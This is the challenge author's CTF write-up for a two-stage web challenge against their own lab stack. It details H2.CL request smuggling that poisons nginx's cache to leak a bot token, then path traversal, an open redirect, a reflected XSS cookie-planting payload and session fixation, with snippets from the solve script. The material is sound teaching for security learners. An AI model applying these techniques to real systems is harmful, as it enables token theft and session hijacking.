# Cite 6 Resto: Writeup

**Challenge:** Cite 6 Resto  
**Category:** Web  
**Difficulty:** Hard  
**Flag:** `Alphactf{i_thought_cite_6_resto_is_unhackable_but_apparently_you_are_a_real_hacker}`

Cite 6 Resto is a challenge I made for AlphaCTF, a CTF hosted at my university. I made two web challenges for it. This was the hardest web challenge in the competition and ended up with 0 solves. This CTF did not allow AI, so participants had to solve everything by hand. The challenge source and solve script are available on [GitHub](https://github.com/f0dh1l/alphactf2k26-web-cite-6-resto) if you want to try it yourself.

This challenge has two stages. First, a bug in a custom HTTP/2 edge proxy lets you smuggle a request into nginx's cache and leak the dashboard bot's token. Second, you use that token in the staff portal, where a path traversal, an open redirect, and a reflected XSS lead to session fixation. The admin bot turns your own `sid` into an admin session.

---

## TL;DR

1. **H2.CL desync on the edge:** the Go edge forwards the client `Content-Length` but still writes the full HTTP/2 `DATA` body to a shared upstream HTTP/1.1 connection to nginx.
2. **Smuggle `/fr/api/me?a=aaa`:** we queue an incomplete `GET /fr/api/me?a=aaa` request, leaving it buffered on the shared upstream connection.
3. **Bot completes the request:** the dashboard bot’s next `/dashboard` request completes the smuggled prefix, so nginx forwards `/fr/api/me?a=aaa` with the bot’s session cookie.
4. **Cache deception/leak:** `/fr/*` responses are cached by nginx (`$scheme$proxy_host$request_uri`, 60s). The bot’s authenticated `/fr/api/me?a=aaa` response is cached and leaks the bot token (`resto-bot`, admin). The query string is arbitrary; it just has to match when we read the cached response.
5. **Token reuse:** the leaked Stage 1 bot token is also the Stage 2 staff support token.
6. **Path traversal in the review bot:** the staff review bot builds `APP_URL + "/tickets/" + ref` with no normalization. A crafted ref like `<tid>/../../login?return_to=...` normalizes to `/login?return_to=...`.
7. **Open redirect:** after login, the staff app follows the attacker-controlled `return_to` parameter. Values starting with `/` are accepted as-is, and absolute URLs are accepted when their hostname ends with an allowed suffix, redirecting the bot to an attacker-controlled URL.
8. **Reflected XSS:** the status page renders `msg` without escaping (`/status?msg=...`, `{{ msg|safe }}`), so our JavaScript runs on the reservation origin.
9. **Session fixation:** the XSS plants the attacker’s `sid` cookie. The bot then calls `/bot/login` (same origin, proxied by nginx to staff, authenticated with the real `FLAG`), which upgrades that `sid` to admin. Since the session ID is not rotated, the attacker’s session becomes admin and `/vault` returns the flag.

---

```mermaid
flowchart TB
    PLAYER["Attacker"]

    subgraph POD["One pod / shared 127.0.0.1"]
        TLS["tls :8443 (host :9305)\nTLS passthrough"]
        EDGE["edge :8081\nH2 -> HTTP/1.1\n(forwards CL, writes full body)"]
        NGINX["nginx :8080\ncache /fr/*  |  block /internal/*\n/bot/login -> staff"]
        APP["app :8000\n/fr/api/me leaks token\n/status reflects msg (XSS)\ndashboard bot polls /dashboard"]
        STAFF["staff :8002\ntickets / reviews / login\n/bot/login upgrades sid\n/vault"]
        BOT["admin bot (Playwright)"]

        TLS --> EDGE --> NGINX
        NGINX --> APP
        NGINX -->|/bot/login| STAFF
    end

    PLAYER -->|"1-2: H2.CL smuggle\n(incomplete GET /fr/api/me?a=aaa)"| TLS
    APP -.->|"3-4: bot completes request\ncached /fr/api/me?a=aaa token leak"| NGINX
    PLAYER -->|"5: fetch cached token"| TLS
    PLAYER -->|"6: submit review ref\n(id=../../login?return_to=...)"| STAFF
    BOT -->|"7: bot visits ref -> /login\n(normalized path traversal)"| STAFF
    BOT -->|"8: login redirect -> /status?msg=XSS"| NGINX
    BOT -->|"9: XSS plants sid, bot calls /bot/login"| NGINX
    PLAYER -->|"10: GET /vault with planted sid"| STAFF
```

---

## Overview

The instance is one pod/team. All containers share the pod network and talk over `127.0.0.1`.

| Container | Listens | Role |
| --- | --- | --- |
| `app` | `8000` | Reservation Flask app, legacy status page, dashboard bot poller |
| `nginx` | `8080` | HTTP/1.1 front end, cache, `/internal/` block, `/bot/login` proxy to staff |
| `edge` | `8081` | HTTP/2 to HTTP/1.1 edge proxy (public TCP-SSL / TLS entry) |
| `staff` | `8002` | Staff portal, tickets/reviews, `/bot/login`, `/vault` (public HTTPS) |
| `bot` | (none) | Playwright review bot for staff tickets |
| `tls` | `8443` -> host `9305` | TLS passthrough to the edge |

Public/local entry points:

- Reservation portal: `https://localhost:9305`
- Staff portal: `http://localhost:9092`

`FLAG` is read from the environment/secret into the staff container. It is not in the handout.

```mermaid
flowchart LR
    U[Player / Browser]

    subgraph POD["One pod / shared 127.0.0.1"]
        TLS["tls :8443\n(host :9305)\nTLS passthrough"]
        EDGE["edge :8081\nHTTP/2 -> HTTP/1.1 proxy"]
        NGINX["nginx :8080\ncache /fr/*\nblock /internal/*\nproxy /bot/login -> staff"]
        APP["app :8000\nreservation portal\nstatus page\n/dashboard bot poller"]
        STAFF["staff :8002\nstaff portal\ntickets / reviews\n/bot/login + /vault"]
        BOT["admin bot (Playwright)"]

        TLS --> EDGE --> NGINX
        NGINX --> APP
        NGINX -->|/bot/login| STAFF
    end

    U -->|HTTPS :9305| TLS
    U -->|HTTP :9092| STAFF
```

The reservation portal is a normal meal-reservation app (register/login, reserve meals, feedback). It also supports signing in with an access token.

![Reservation portal: sign in page (token login available)](images/image-3.png)

![Reservation portal: register page](images/image-4.png)

---

## Application Architecture

### 1) The edge (HTTP/2 -> HTTP/1.1 translator)

The edge is a small Go reverse proxy. Players speak **HTTP/2** to it, and it forwards requests to nginx over plain **HTTP/1.1**.

It forwards the client-supplied `Content-Length` header, and it also writes the full HTTP/2 body bytes.

```go
for _, kv := range headers {
    k := strings.ToLower(kv[0])
    if strings.HasPrefix(k, ":") { continue }
    switch k {
    case "host", "connection", "keep-alive", "proxy-connection", "transfer-encoding", "upgrade", "te", "trailer":
        continue
    }
    fmt.Fprintf(&b, "%s: %s\r\n", kv[0], v)
}
fmt.Fprintf(&b, "Connection: keep-alive\r\n\r\n")
b.Write(body)
```

It also reuses one upstream connection for everyone:

```go
type upstream struct {
    mu    sync.Mutex
    conn  net.Conn
    br    *bufio.Reader
    host  string
    port  string
}
```

This means the `Content-Length` seen by nginx and the real body bytes sent upstream can be different. Also, because the upstream connection is shared, leftover bytes from one request can affect the next request on that same connection.

```mermaid
flowchart LR
    A["Attacker (HTTP/2)\nPOST /feedback\nContent-Length: 0\nDATA: GET /fr/api/me?a=aaa ... X-Pad:"] --> E["Edge\nSends header: Content-Length: 0\nSends all DATA bytes anyway"]
    E --> N["Nginx (HTTP/1.1)\nReads 0 bytes as /feedback body\nNo bytes from DATA are consumed"]
    N --> Q["Left in buffer (next request)\nGET /fr/api/me?a=aaa ... X-Pad: ..."]
```

### 2) Nginx cache

Nginx sits behind the edge, forwards to the Flask app, and caches some responses.

`nginx/default.conf`:

```nginx
location /fr/ {
    proxy_cache alerts;
    proxy_cache_valid 200 60s;
    proxy_cache_key "$scheme$proxy_host$request_uri";
    proxy_pass http://app:8000;
}

location /internal/ {
    return 403;
}

location = /bot/login {
    proxy_pass http://staff:8002;
    proxy_set_header Host $host;
}

location /api/ {
    proxy_pass http://app:8000;
}

location / {
    proxy_pass http://app:8000;
}
```

Important details:
- `/fr/*` is cached for 60 seconds.
- The cache key is the full URI (`$scheme$proxy_host$request_uri`), so `/fr/api/me?a=aaa` must be requested with the same URI to hit the same cache entry.
- `/internal/*` is blocked from outside (403).
- `/api/*` is proxied but not cached.
- `location = /bot/login` on the reservation origin is proxied to the **staff** app, not the reservation app.

### 3) Reservation app (Stage 1)

The reservation app is a normal Flask portal (register/login, reserve meals, feedback) plus a dashboard bot.

The sensitive endpoint `/api/me` (and its French variant `/fr/api/me`) returns the current user and token:

```py
def me():
    user = session_user()
    if user is None:
        return jsonify(error="unauthorized"), 401
    return jsonify(user=user["username"], role=user["role"], token=user["token"])


for _prefix in ("", "/fr"):
    for _name, _view in (("me", me), ("admin/reservations", admin_reservations)):
        endpoint = _name.replace("/", "_")
        if _prefix:
            endpoint = f"{endpoint}_fr"
        app.add_url_rule(f"{_prefix}/api/{_name}", endpoint=endpoint, view_func=_view)
```

The app sets cache headers like this:

```py
@app.after_request
def cache_control(response):
    path = request.path
    if path.startswith("/api/") or _api_path(path, "admin"):
        response.headers["Cache-Control"] = "private, no-store"
    return response
```

The dashboard bot logs in as `resto-bot` and repeatedly polls `/dashboard` through the edge with its session cookie:

```py
status, headers, body = h2_request(
    HOST,
    PORT,
    "GET",
    "/dashboard",
    headers={"cookie": f"session={SESSION}", "user-agent": "cite6-resto-bot/1.0"},
    authority=AUTHORITY,
    timeout=10,
)
```

![Reservation dashboard (bot polls /dashboard through the edge)](images/image-2.png)

### 4) Staff portal (Stage 2)

The staff app is a separate Flask app for support tickets/reviews. It also exposes `/vault`, which returns the flag for admin users.

It imports the Stage 1 bot token and uses it as the staff support token:

```py
support_token = cfg("support_token", _fetch_stage1_bot_token)
SCOPES = {SUPPORT_TOKEN: {"ticket:create"}}
```

The review bot builds the URL for a review like this:

```py
ref = str(review.get("ticket_ref") or "").strip()
url = f"{APP_URL}/tickets/{ref}"
page.goto(url, wait_until="domcontentloaded", timeout=10000)
```

The login endpoint reads a `return_to` parameter and validates it like this:

```py
def _safe_return_to(value):
    value = (value or "").strip()
    if not value:
        return "/dashboard"
    if value.startswith("/"):
        return value
    p = urlparse(value)
    if p.scheme not in ("http", "https"):
        return "/dashboard"
    host = (p.hostname or "").lower()
    allowed = any(host == suf or host.endswith("." + suf) for suf in ALLOWED_URL_SUFFIXES)
    if not allowed:
        return "/dashboard"
    return value
```

After a successful login, it updates the current session row:

```py
conn.execute("update sessions set username=?, role=?, csrf=? where sid=?", (ADMIN_USER, "admin", new_csrf, g.sid))
conn.commit()
```

The status page renders `msg` like this:

```py
@app.get("/status/")
@app.get("/status")
def status_page():
    msg = request.args.get("msg", "All systems operational.")
    return render_template("status.html", msg=msg)
```

```html
<div>{{ msg|safe }}</div>
```

When the bot is on a `/status` page, it does this:

```py
status = page.evaluate(
    """async (token) => {
        const r = await fetch('/bot/login', {
            method: 'POST',
            credentials: 'include',
            headers: {'content-type': 'application/json'},
            body: JSON.stringify({token})
        });
        return r.status;
    }""",
    FLAG,
)
```

The `/bot/login` endpoint checks the flag and updates the current session:

```py
if not token or not hmac.compare_digest(token, FLAG):
    return jsonify({"error": "unauthorized"}), 401
conn.execute("update sessions set username=?, role=?, csrf=? where sid=?", (ADMIN_USER, "admin", secrets.token_hex(16), g.sid))
```

![Staff portal: support access page](images/image-6.png)

## Stage 1: Steal the dashboard bot token

### Vulnerability: H2.CL request smuggling

The edge forwards the client `Content-Length` to nginx, but it also forwards the full HTTP/2 DATA body. Nginx uses HTTP/1.1 rules, so it reads only `Content-Length` bytes as the request body. Any extra bytes stay in the shared upstream connection and are treated as the start of the next request.

This is dangerous here because the edge reuses one upstream connection, so leftover bytes from our request can be completed by another user's request.

### Vulnerability: Cache and auth mismatch

`/fr/api/me` returns the current user's token. Nginx caches `/fr/*` responses for 60 seconds using `$scheme$proxy_host$request_uri` as the cache key. The app only adds `Cache-Control: private, no-store` for paths starting with `/api/` (or admin API paths). Since `/fr/api/me` starts with `/fr/`, it misses that rule and can be cached.

If the dashboard bot's authenticated response is cached, anyone can fetch the same URI and read the token.

### Exploit chain

We send an H2 `POST /feedback` with `content-length: 0` and a body containing the start of a second HTTP/1.1 request:

```text
GET /fr/api/me?a=aaa HTTP/1.1
X-Pad: 
```

Nginx reads 0 body bytes for `/feedback` and leaves `GET /fr/api/me?a=aaa ... X-Pad: ` buffered on the shared upstream connection. The trailing space after `X-Pad:` is intentional: the request is incomplete, so when the dashboard bot’s next `/dashboard` request arrives on the same connection, it completes that smuggled request.

Because the completing request is the bot’s authenticated request, nginx serves `/fr/api/me?a=aaa` as the bot and stores the response in cache. We then fetch the same URI and get the cached JSON.

```mermaid
sequenceDiagram
    autonumber
    participant A as Attacker
    participant E as Edge (H2->H1)
    participant N as Nginx (cache)
    participant App as App
    participant B as Dashboard bot

    A->>E: H2 POST /feedback (CL: 0) + extra bytes: "GET /fr/api/me?a=aaa ... X-Pad:"
    E->>N: HTTP/1.1 request (forwards CL + full body)
    N->>App: /feedback (reads 0 body bytes)
    Note over N: leftover bytes stay in connection:\n"GET /fr/api/me?a=aaa ... X-Pad: "

    B->>E: normal GET /dashboard (with bot session cookie)
    E->>N: forwards bot request on same upstream connection
    Note over N: bot request completes the smuggled prefix
    N->>App: /fr/api/me?a=aaa (as bot, authenticated)
    App-->>N: 200 JSON {user: resto-bot, token: ...}
    N-->>N: cache /fr/api/me?a=aaa response

    A->>E: GET /fr/api/me?a=aaa
    E->>N: GET /fr/api/me?a=aaa
    N-->>A: X-Cache-Status: HIT + leaked bot token
```

```python
h2_request(
    portal,
    "POST",
    "/feedback",
    headers=[
        ("content-type", "application/x-www-form-urlencoded"),
        ("content-length", "0"),
    ],
    body=SMUGGLED_PREFIX,
    authority="resto.cite6.local",
)
time.sleep(wait + 2)
status, headers, body = h2_request(portal, "GET", "/fr/api/me?a=aaa", authority="resto.cite6.local")
```

![Stage 1: H2.CL smuggled POST /feedback (CL: 0) carrying the incomplete GET /fr/api/me?a=aaa prefix](images/image3333.jpg)

When it lands, the cached JSON leaks the token:

```json
{"role":"admin","token":"<bot token>","user":"resto-bot"}
```

![Stage 1: cached /fr/api/me?a=aaa response (X-Cache-Status: HIT) leaking the bot token](images/image333.jpg)

That token is the Stage 1 bot token and also the Stage 2 staff support token.

With the leaked token we can sign in as the bot / access staff tooling:

![Logged in as resto-bot: staff tools / reservation portal view](images/image-5.png)

## Stage 2: Turn the token into an admin session

### Vulnerability: Support token reuse

The staff app uses the Stage 1 bot token as its support token. So the token leaked in Stage 1 can be used directly on the staff portal.

### Vulnerability: Path traversal in review URL

The review bot builds the target URL like this:

```text
APP_URL + "/tickets/" + ref
```

It does not validate or normalize `ref`. If `ref` contains `../`, the browser resolves it when visiting the URL. For example, `<tid>/../../login?...` becomes `/login?...`.

### Vulnerability: Open redirect

The login page accepts a `return_to` value. The check is weak:
- any value starting with `/` is accepted as is, including protocol-relative URLs like `//evil.example`
- absolute `http/https` URLs are accepted when the host equals or is a suffix match of an allowed host (`127.0.0.1`, `localhost`, `nginx` in local compose)

For this chain we use an allowed absolute URL on the internal nginx origin.

### Vulnerability: Reflected XSS

The status page renders `msg` with `|safe`, so user-controlled HTML/JavaScript is executed in the page.

### Vulnerability: Session fixation

Session fixation happens when an attacker can make a victim use a session ID that the attacker already knows, and the application keeps that same session ID after login or privilege change.

In this app, the XSS can set `document.cookie` to the attacker's `sid` on the reservation origin. Later, the bot posts the real `FLAG` to `/bot/login`. Staff checks the flag and upgrades the **current** session row to admin, but it does not create a new session ID. So the attacker's known `sid` becomes an admin session.

### Exploit chain

```mermaid
sequenceDiagram
    autonumber
    participant A as Attacker
    participant S as Staff portal
    participant B as Admin bot (Playwright)
    participant N as Nginx (reservation origin)
    participant App as Status page (app)

    A->>S: GET /portal -> receives attacker sid
    A->>S: POST /tickets (Bearer support token)
    A->>S: POST /reviews/submit<br/>id = tid/../../login?return_to=http://nginx:8080/%73tatus?msg=<XSS>

    B->>S: GET /tickets/tid/../../login?return_to=...
    Note over B,S: browser normalizes path -> /login?return_to=...
    B->>S: POST /login (admin creds)
    S-->>B: 302 redirect to return_to (open redirect)

    B->>N: GET /%73tatus?msg=<XSS>
    N->>App: /status?msg=<XSS>
    App-->>B: HTML with reflected XSS
    Note over B: XSS runs:<br/>1) document.cookie = sid=ATTACKER_SID<br/>2) history.replaceState('/status?x=1')

    B->>N: POST /bot/login (FLAG, credentials: include)
    N->>S: proxy /bot/login to staff
    S-->>S: verify FLAG, upgrade current sid -> admin
    S-->>B: 200 ok

    A->>S: GET /vault (Cookie: sid=ATTACKER_SID)
    S-->>A: 200 FLAG
```

1. **Get an attacker session**  
   Open the staff portal and save the issued `sid`.

2. **Use the leaked support token**  
   The leaked Stage 1 bot token is accepted by the staff portal (`ticket:create`).

![Staff support console: token accepted (ticket:create)](images/image-7.png)

![Staff support console: ticket API / reviews/submit and status page reference](images/image-8.png)

3. **Create a ticket and submit a malicious review ref**  
   Submit a review with a crafted `id`/ref:

   ```text
   <tid>/../../login?return_to=http://nginx:8080/%73tatus?msg=<script>...</script>
   ```

   The bot visits `/tickets/<ref>`, and the browser normalizes it to:

   ```text
   /login?return_to=...
   ```

![Stage 2: Burp: POST /reviews/submit with id=../../login?return_to=...%73tatus... (cookie plant + replaceState)](images/image-11.png)

4. **Trigger the open redirect and XSS**  
   The bot logs in, then follows `return_to` to the allowed nginx origin. The status page reflects `msg`, so this payload runs:

   ```html
   <script>
     document.cookie='sid=<ATTACKER_SID>;path=/';
     history.replaceState(0,0,'/status?x=1')
   </script>
   ```

   It plants our `sid` on the reservation origin and changes the URL so the bot treats the page as a status page.

   > Note: the bot auto-calls `/bot/login` on any URL containing `/status`. To avoid poisoning the login page CSRF, the path is sent as `/%73tatus` (Chromium keeps it encoded on the login URL) and the XSS restores the URL with `history.replaceState(0,0,'/status?x=1')` once it runs.

![Status page reflects msg (XSS sink)](images/image-9.png)

A quick webhook test confirms the injected script executes in the browser:

![Stage 2: Burp: review submission (webhook XSS test payload)](images/image.png)

![Webhook received: injected script executed](images/image-1.png)

5. **Let the bot upgrade the planted session**  
   The bot sees `/status` and posts the real `FLAG` to same-origin `/bot/login` (credentials included). Nginx proxies `/bot/login` to staff. Staff verifies the flag and upgrades the current `sid` to admin. Since that `sid` is ours, our session becomes admin.

6. **Read the vault**  
   Open `/vault` on the staff portal with that same `sid`.

![GET /vault returns the flag (admin session)](images/image-10.png)

(The screenshot above is from the local compose stack, which uses the handout placeholder `Alphactf{fake_flag}`; the deployed instance returned the real flag below.)

And the flag drops:

```text
Alphactf{i_thought_cite_6_resto_is_unhackable_but_apparently_you_are_a_real_hacker}
```

---

## Reproduction

I wrote a solve script for the full chain: [github.com/f0dh1l/alphactf2k26-web-cite-6-resto](https://github.com/f0dh1l/alphactf2k26-web-cite-6-resto)

### Local (docker-compose)

```bash
# from repo root
docker compose -f challenge/docker-compose.yml up -d --build

# run solver (proxy is optional; pass --proxy http://127.0.0.1:8080 to route through Burp)
python3 solution/solve.py --portal https://localhost:9305 --staff http://localhost:9092 --status-url http://nginx:8080
```

Expected (the local compose uses the handout placeholder `Alphactf{fake_flag}`):

```text
[+] flag: Alphactf{fake_flag}
```

Against the deployed instance, the same solver prints the real flag shown at the top of the writeup.
